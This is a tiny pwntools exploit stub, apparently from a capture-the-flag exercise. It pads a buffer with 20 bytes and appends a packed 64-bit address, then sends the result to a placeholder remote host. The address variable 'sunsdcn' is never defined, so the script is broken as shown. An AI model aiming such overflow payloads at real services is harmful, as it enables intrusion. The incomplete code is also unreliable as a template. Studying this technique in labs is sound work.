from pwn import *
import re
context.log_level = 'info'
payload = b'a'*20
payload += p64(sunsdcn)


io = remote('example.invalid', 0)
io.send(payload)
